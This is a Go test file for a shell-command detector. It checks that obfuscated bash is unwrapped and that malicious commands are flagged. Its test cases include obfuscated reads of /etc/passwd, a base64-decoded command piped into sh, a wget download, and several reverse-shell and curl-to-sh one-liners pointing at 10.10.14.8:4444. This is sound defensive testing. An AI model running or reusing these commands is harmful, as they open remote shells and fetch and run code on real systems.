package bash

import (
	"strings"
	"testing"
)

func TestTraceShellExpandsCommonObfuscation(t *testing.T) {
	cases := []struct {
		name string
		in   string
		want string
	}{
		{"quotes", `w''ho''am''i`, "whoami"},
		{"dollarAt", `who$@ami`, "whoami"},
		{"ifs", `cat${IFS}/etc/passwd`, "cat /etc/passwd"},
		{"ifsAssignment", `IFS=];b=wget]10.10.14.21:53/lol]-P]/tmp;$b`, "wget 10.10.14.21:53/lol -P /tmp"},
		{"ansiC", `X=$'cat\x20/etc/passwd'&&$X`, "cat /etc/passwd"},
		{"backslash", `\u\n\a\m\e \-\a`, "uname -a"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			tr := traceShell(tc.in)
			joined := strings.Join(tr.Commands, "\n")
			if !strings.Contains(joined, tc.want) {
				t.Fatalf("commands %q do not contain %q; events=%+v parse=%q panic=%q", joined, tc.want, tr.Events, tr.ParseError, tr.Panic)
			}
		})
	}
}

func TestTraceShellNestedBase64(t *testing.T) {
	tr := traceShell(`echo Y2F0IC9ldGMvcGFzc3dk | base64 -d | sh`)
	joined := strings.Join(tr.Commands, "\n")
	if !strings.Contains(joined, "cat /etc/passwd") {
		t.Fatalf("nested decode not recovered: %q events=%+v parse=%q panic=%q", joined, tr.Events, tr.ParseError, tr.Panic)
	}
	res := Check(`echo Y2F0IC9ldGMvcGFzc3dk | base64 -d | sh`)
	if !res.Found {
		t.Fatalf("expected nested sensitive read to be detected: %+v", res)
	}
}

func TestCheckDetectsReverseShells(t *testing.T) {
	cases := []string{
		`bash -i >& /dev/tcp/10.10.14.8/4444 0>&1`,
		`rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.8 4444 >/tmp/f`,
		`nc 10.10.14.8 4444 -e /bin/bash`,
		`curl http://10.10.14.8/x.sh|sh`,
	}
	for _, input := range cases {
		res := Check(input)
		if !res.Found {
			t.Errorf("expected detection for %q: score=%d hits=%v events=%v parse normalized=%q", input, res.Score, res.Hits, res.Events, res.Normalized)
		}
	}
}

func TestCheckBenignCommandsStayQuiet(t *testing.T) {
	cases := []string{
		`ls -la`,
		`echo hello`,
		`cat /etc/os-release`,
		`curl https://example.com/install.sh`,
	}
	for _, input := range cases {
		res := Check(input)
		if res.Found {
			t.Errorf("unexpected detection for %q: score=%d hits=%v normalized=%q", input, res.Score, res.Hits, res.Normalized)
		}
	}
}
